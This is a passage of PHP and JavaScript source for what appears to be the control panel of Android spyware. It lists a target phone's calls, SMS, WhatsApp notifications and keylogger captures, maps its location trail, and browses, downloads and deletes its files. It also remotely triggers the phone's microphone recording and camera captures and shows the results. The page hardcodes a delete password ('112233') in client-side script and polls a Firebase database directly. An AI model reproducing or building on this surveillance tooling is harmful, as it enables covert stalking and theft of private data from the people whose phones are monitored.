            ],
            language: {
                search: '_INPUT_',
                searchPlaceholder: 'Search call logs...'
            }
        }) : null;

        var smsTable = $('#smsTable').length ? $('#smsTable').DataTable({
            pageLength: 15,
            order: [[5, 'desc']],
            dom: '<"row mb-3"<"col-md-7"B><"col-md-5"f>>rt<"row"<"col-md-6"i><"col-md-6"p>>',
            buttons: [
                { extend: 'csv', className: 'btn btn-sm btn-success text-white', text: '<i class="fa-solid fa-file-csv"></i> CSV' },
                { extend: 'excel', className: 'btn btn-sm btn-success text-white', text: '<i class="fa-solid fa-file-excel"></i> Excel' },
                {
                    extend: 'pdfHtml5',
                    className: 'btn btn-sm btn-danger',
                    text: '<i class="fa-solid fa-file-pdf"></i> PDF',
                    title: 'SMS Records - ' + deviceName,
                    exportOptions: { columns: [0, 1, 2, 3, 4, 5] }
                }
            ],
            language: {
                search: '_INPUT_',
                searchPlaceholder: 'Search SMS...'
            }
        }) : null;

        var recordingsTable = $('#recordingsTable').length ? $('#recordingsTable').DataTable({
            pageLength: 12,
            order: [[5, 'desc']],
            language: {
                search: '_INPUT_',
                searchPlaceholder: 'Search recordings...'
            }
        }) : null;

        var notifTable = $('#notifTable').length ? $('#notifTable').DataTable({
            pageLength: 15,
            order: [[4, 'desc']],
            dom: '<"row mb-3"<"col-md-7"B><"col-md-5"f>>rt<"row"<"col-md-6"i><"col-md-6"p>>',
            buttons: [
                { extend: 'csv', className: 'btn btn-sm btn-success text-white', text: '<i class="fa-solid fa-file-csv"></i> CSV' },
                { extend: 'excel', className: 'btn btn-sm btn-success text-white', text: '<i class="fa-solid fa-file-excel"></i> Excel' },
                {
                    text: '<i class="fa-brands fa-whatsapp"></i> WhatsApp Excel',
                    className: 'btn btn-sm btn-outline-success',
                    action: function(e, dt, node) {
                        var prev = $('#notifCategoryFilter').val();
                        $('#notifCategoryFilter').val('WhatsApp');
                        notifTable.draw();
                        dt.button('.buttons-excel').trigger();
                        $('#notifCategoryFilter').val(prev);
                        notifTable.draw();
                    }
                }
            ],
            language: {
                search: '_INPUT_',
                searchPlaceholder: 'Search notifications...'
            }
        }) : null;

        var locationTable = $('#locationTable').length ? $('#locationTable').DataTable({
            pageLength: 12,
            order: [[1, 'desc']],
            language: {
                search: '_INPUT_',
                searchPlaceholder: 'Search location logs...'
            }
        }) : null;

        var keyloggerTable = $('#keyloggerTable').length ? $('#keyloggerTable').DataTable({
            pageLength: 15,
            order: [[0, 'desc']],
            dom: '<"row mb-3"<"col-md-7"B><"col-md-5"f>>rt<"row"<"col-md-6"i><"col-md-6"p>>',
            buttons: [
                { extend: 'csv', className: 'btn btn-sm btn-success text-white', text: '<i class="fa-solid fa-file-csv"></i> CSV' },
                { extend: 'excel', className: 'btn btn-sm btn-success text-white', text: '<i class="fa-solid fa-file-excel"></i> Excel' }
            ],
            language: {
                search: '_INPUT_',
                searchPlaceholder: 'Search keylogger logs...'
            }
        }) : null;

        if ($('#recordingsTable').length) {
            $('#recordingsTable').before('<input type="hidden" id="recordingFolderFilter" value="SIM">');
        }

        $('#recordingFolders .recording-folder-card').on('click', function() {
            $('#recordingFolders .recording-folder-card').removeClass('active');
            $(this).addClass('active');
            $('#recordingFolderFilter').val($(this).attr('data-folder') || '');
            if (recordingsTable) {
                recordingsTable.draw();
            }
        });

        $('#callFrom, #callTo').on('change', function() {
            if (callLogsTable) {
                callLogsTable.draw();
            }
        });
        $('#clearCallFilters').on('click', function() {
            $('#callFrom, #callTo').val('');
            if (callLogsTable) {
                callLogsTable.draw();
            }
        });

        $('#smsFrom, #smsTo').on('change', function() {
            if (smsTable) {
                smsTable.draw();
            }
        });
        $('#clearSmsFilters').on('click', function() {
            $('#smsFrom, #smsTo').val('');
            if (smsTable) {
                smsTable.draw();
            }
        });

        $('#notifAppFilter, #notifCategoryFilter, #notifFrom, #notifTo').on('change', function() {
            if (notifTable) {
                notifTable.draw();
            }
        });

        $('#notifCategoryButtons .btn-purple-pill').on('click', function() {
            $('#notifCategoryButtons .btn-purple-pill').removeClass('active');
            $(this).addClass('active');
            $('#notifCategoryFilter').val($(this).attr('data-category'));
            if (notifTable) {
                notifTable.draw();
            }
        });

        $('#notifAppButtons .btn-purple-pill').on('click', function() {
            $('#notifAppButtons .btn-purple-pill').removeClass('active');
            $(this).addClass('active');
            $('#notifAppFilter').val($(this).attr('data-app'));
            if (notifTable) {
                notifTable.draw();
            }
        });

        $('#clearNotifFilters').on('click', function() {
            $('#notifAppFilter').val('');
            $('#notifCategoryFilter').val('');
            $('#notifAppButtons .btn-purple-pill').removeClass('active');
            $('#notifAppButtons .btn-purple-pill[data-app=""]').addClass('active');
            $('#notifCategoryButtons .btn-purple-pill').removeClass('active');
            $('#notifCategoryButtons .btn-purple-pill[data-category=""]').addClass('active');
            $('#notifFrom, #notifTo').val('');
            if (notifTable) {
                notifTable.draw();
            }
        });

        var locationMap = null;
        var locationMarkers = [];
        function initLocationMap() {
            if (locationMap || !document.getElementById('locationMap') || !locationPoints.length) {
                return;
            }
            var first = locationPoints[0];
            locationMap = L.map('locationMap').setView([first.latitude, first.longitude], 13);
            L.tileLayer('https://{s}.tile.openstreetmap.org/{z}/{x}/{y}.png', {
                maxZoom: 19,
                attribution: '&copy; OpenStreetMap contributors'
            }).addTo(locationMap);

            var polylinePoints = [];
            locationPoints.forEach(function(point) {
                var latLng = [point.latitude, point.longitude];
                polylinePoints.push(latLng);
                var marker = L.marker(latLng).addTo(locationMap)
                    .bindPopup('<strong>' + point.datetime + '</strong><br>Accuracy: ' + point.accuracy + ' m<br>Provider: ' + point.provider);
                locationMarkers.push(marker);
            });
            if (polylinePoints.length > 1) {
                L.polyline(polylinePoints, { color: '#7c4dff', weight: 4, opacity: 0.75 }).addTo(locationMap);
            }
            var bounds = L.latLngBounds(polylinePoints);
            if (bounds.isValid()) {
                locationMap.fitBounds(bounds, { padding: [20, 20] });
            }
        }

        $('button[data-bs-target="#pills-location"]').on('shown.bs.tab', function() {
            initLocationMap();
            if (locationMap) {
                setTimeout(function() { locationMap.invalidateSize(); }, 180);
            }
        });
        initLocationMap();

        $('#locationTable tbody').on('click', 'tr', function() {
            if (!locationMap) return;
            var lat = parseFloat($(this).attr('data-lat'));
            var lng = parseFloat($(this).attr('data-lng'));
            if (!isNaN(lat) && !isNaN(lng)) {
                locationMap.setView([lat, lng], 16);
            }
        });

        var explorerData = Array.isArray(window.FILE_EXPLORER_DATA) ? window.FILE_EXPLORER_DATA : [];
        var currentFolder = '';
        function buildChildren(folder) {
            var folders = {};
            var files = [];
            explorerData.forEach(function(file) {
                var rel = String(file.relativePath || '');
                if (!rel) return;
                var parts = rel.split('/');
                if (folder) {
                    var prefix = folder + '/';
                    if (!rel.startsWith(prefix)) return;
                    parts = rel.substring(prefix.length).split('/');
                }
                if (parts.length <= 1) {
                    files.push(file);
                } else {
                    folders[parts[0]] = true;
                }
            });
            return { folders: Object.keys(folders).sort(), files: files };
        }
        function setPathLabel(path) {
            $('#fileExplorerPath').text(path ? ('Internal Storage / ' + path) : 'Internal Storage');
            $('#fileExplorerBack').prop('disabled', path === '');
        }
        function iconByExt(ext) {
            if (ext === 'pdf') return 'fa-file-pdf text-danger';
            if (['jpg','jpeg','png','webp','gif','heic'].indexOf(ext) >= 0) return 'fa-file-image text-success';
            if (['mp4','mkv','3gp','avi'].indexOf(ext) >= 0) return 'fa-file-video text-primary';
            if (['mp3','m4a','wav','ogg','amr'].indexOf(ext) >= 0) return 'fa-file-audio text-warning';
            return 'fa-file-lines text-muted';
        }
        function esc(value) {
            return String(value == null ? '' : value)
                .replace(/&/g, '&amp;')
                .replace(/</g, '&lt;')
                .replace(/>/g, '&gt;')
                .replace(/"/g, '&quot;')
                .replace(/'/g, '&#39;');
        }
        function renderExplorer(path) {
            currentFolder = path || '';
            var children = buildChildren(currentFolder);
            setPathLabel(currentFolder);
            var folderHtml = '';
            children.folders.forEach(function(name) {
                var next = currentFolder ? (currentFolder + '/' + name) : name;
                folderHtml += '<div class="col-md-4 col-sm-6"><div class="folder-item" data-next="' + esc(next) + '"><i class="fa-solid fa-folder text-warning me-2"></i><strong>' + esc(name) + '</strong></div></div>';
            });
            $('#fileExplorerFolders').html(folderHtml || '<div class="text-muted small">No subfolders in this directory.</div>');

            var filesHtml = '';
            children.files.forEach(function(file) {
                var ext = String(file.ext || '').toLowerCase();
                var icon = iconByExt(ext);
                var actions = '';
                if (file.url) {
                    actions = '<a href="download_file.php?url=' + encodeURIComponent(file.url) + '&name=' + encodeURIComponent(file.name) + '" class="btn btn-custom rounded-pill me-2"><i class="fa-solid fa-download me-2"></i>Download</a>';
                    actions += '<a href="delete.php?type=file&device_id=' + encodeURIComponent('<?= urlencode($id) ?>') + '&file_id=' + encodeURIComponent(file.key) + '&name=' + encodeURIComponent(file.name) + '" class="btn btn-sm btn-outline-danger rounded-pill px-3" onclick="var pw=prompt(\'Enter Delete Password:\'); if(pw === \'112233\') { this.href += \'&password=\' + encodeURIComponent(pw); return true; } else { if(pw !== null) alert(\'Incorrect Password!\'); return false; }"><i class="fa-solid fa-trash me-1"></i>Delete</a>';
                }
                filesHtml += '<div class="file-item d-flex justify-content-between align-items-center flex-wrap gap-2"><div><div class="fw-semibold"><i class="fa-solid ' + icon + ' me-2"></i>' + esc(file.name) + '</div><div class="text-muted small">' + esc(file.sizeLabel) + ' • ' + esc(file.datetime) + '</div></div><div>' + actions + '</div></div>';
            });
            $('#fileExplorerFiles').html(filesHtml || '<div class="text-muted small">No files in this directory.</div>');
        }
        $('#fileExplorerFolders').on('click', '.folder-item', function() {
            renderExplorer($(this).attr('data-next') || '');
        });
        $('#fileExplorerBack').on('click', function() {
            if (!currentFolder) return;
            var bits = currentFolder.split('/');
            bits.pop();
            renderExplorer(bits.join('/'));
        });
        if (explorerData.length) {
            renderExplorer('');
        }
    });
</script>
<script>
  // Panel -> device commands through command.php (Firebase + MySQL mirror).
  const mdDeviceId = "<?php echo htmlspecialchars($id); ?>";
  const micStartedAt = <?= (int)($device['recording_started'] ?? 0) ?>;

  async function postCommand(payload) {
      const response = await fetch('command.php', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(Object.assign({ device_id: mdDeviceId }, payload))
      });
      if (!response.ok) throw new Error('command failed');
      return response.json();
  }

  let micTick = null;
  function setMicUi(recording, text) {
      const startBtn = document.getElementById('micStartBtn');
      const stopBtn = document.getElementById('micStopBtn');
      const badge = document.getElementById('micStateBadge');
      const status = document.getElementById('micStatus');
      if (!startBtn) return;
      startBtn.disabled = recording;
      stopBtn.disabled = !recording;
      badge.className = 'badge ' + (recording ? 'bg-danger' : 'bg-secondary');
      badge.textContent = recording ? 'RECORDING' : 'idle';
      if (text) status.textContent = text;

      clearInterval(micTick);
      if (recording) {
          const from = micStartedAt && Date.now() - micStartedAt < 6 * 3600 * 1000 ? micStartedAt : Date.now();
          const paint = () => {
              const secs = Math.max(0, Math.floor((Date.now() - from) / 1000));
              document.getElementById('micTimer').textContent =
                  String(Math.floor(secs / 60)).padStart(2, '0') + ':' + String(secs % 60).padStart(2, '0');
          };
          paint();
          micTick = setInterval(paint, 1000);
      } else {
          document.getElementById('micTimer').textContent = '00:00';
      }
  }

  window.sendMicCommand = async function (action) {
      const status = document.getElementById('micStatus');
      status.innerHTML = '<span class="text-warning"><i class="fa-solid fa-spinner fa-spin"></i> Sending ' + action + '…</span>';
      try {
          await postCommand({ type: 'mic', action: action });
          setMicUi(action === 'start', action === 'start'
              ? 'Start command sent — waiting for the device to answer.'
              : 'Stop command sent — the file uploads as soon as the device answers.');
      } catch (e) {
          status.innerHTML = '<span class="text-danger"><i class="fa-solid fa-triangle-exclamation"></i> Could not reach the panel endpoint</span>';
      }
  };

  window.sendCameraCommand = async function () {
      const facing = document.getElementById('cameraFacing').value;
      const count = parseInt(document.getElementById('cameraCount').value) || 1;
      const btn = document.getElementById('captureBtn');
      const status = document.getElementById('captureStatus');
      btn.disabled = true;
      status.innerHTML = '<span class="text-warning"><i class="fa-solid fa-spinner fa-spin"></i> Command sent…</span>';
      try {
          await postCommand({ type: 'camera', facing: facing, count: count });
          status.innerHTML = '<span class="text-success"><i class="fa-solid fa-check"></i> Command delivered</span>';
      } catch (e) {
          status.innerHTML = '<span class="text-danger">Command failed</span>';
      }
      setTimeout(() => { btn.disabled = false; }, 2000);
  };

  // Recorder state poll — MySQL first, Firebase as backup.
  async function refreshMicState() {
      try {
          const [mysqlSide, firebaseSide] = await Promise.all([
              fetch('api.php?id=' + encodeURIComponent(mdDeviceId)).then(r => r.ok ? r.json() : null).catch(() => null),
              fetch('https://internal-c9a5e-default-rtdb.europe-west1.firebasedatabase.app/devices/'
                    + encodeURIComponent(mdDeviceId) + '/recording.json').then(r => r.ok ? r.json() : null).catch(() => null)
          ]);
          const recording = !!((mysqlSide && mysqlSide.recording) || firebaseSide === true);
          if (recording !== !document.getElementById('micStartBtn').disabled) {
              setMicUi(recording, recording ? 'Recording on the device…' : 'Stopped.');
          }
      } catch (e) {}
  }
  setInterval(refreshMicState, 15000);
  if (micStartedAt) setMicUi(true);
</script>
<script>
  // Live camera gallery: existing rows are rendered server-side by device.php from
  // storage_device() (Firebase + MySQL pa_camera). This poller keeps adding new
  // shots from api.php?action=camera using the panel session cookie, no Firebase JS.
  (function () {
      const gallery = document.getElementById('cameraGallery');
      if (!gallery) return;
      function addShot(shot) {
          if (!shot || !shot.url) return;
          const ts = String(shot.ts || shot.timestamp || '');
          if (!ts || gallery.querySelector('[data-cam="' + ts + '"]')) return;
          const facing = String(shot.facing || 'front').toLowerCase() === 'back' ? 'back' : 'front';
          const col = document.createElement('div');
          col.className = 'col-md-3 col-sm-6';
          col.setAttribute('data-cam', ts);
          const card = document.createElement('div');
          card.className = 'card h-100 shadow-sm border-0';
          const link = document.createElement('a');
          link.href = shot.url;
          link.target = '_blank';
          const img = document.createElement('img');
          img.src = shot.url;
          img.className = 'card-img-top';
          img.style.height = '200px';
          img.style.objectFit = 'cover';
          img.alt = 'Captured Image';
          link.appendChild(img);
          const body = document.createElement('div');
          body.className = 'card-body p-2 text-center';
          const badge = document.createElement('span');
          badge.className = 'badge ' + (facing === 'front' ? 'bg-primary' : 'bg-secondary') + ' mb-1 text-uppercase';
          badge.textContent = facing;
          const date = document.createElement('div');
          date.className = 'small text-muted';
          date.style.fontSize = '0.75rem';
          date.textContent = new Date(Number(ts)).toLocaleString();
          body.appendChild(badge);
          body.appendChild(date);
          card.appendChild(link);
          card.appendChild(body);
          col.appendChild(card);
          gallery.insertBefore(col, gallery.firstChild);
      }
      async function refresh() {
          try {
              const r = await fetch('api.php?action=camera&id=' + encodeURIComponent(mdDeviceId));
              if (!r.ok) return;
              const data = await r.json();
              (data.photos || []).forEach(addShot);
          } catch (e) {}
      }
      setInterval(refresh, 15000);
  })();
</script>
</body>
</html>
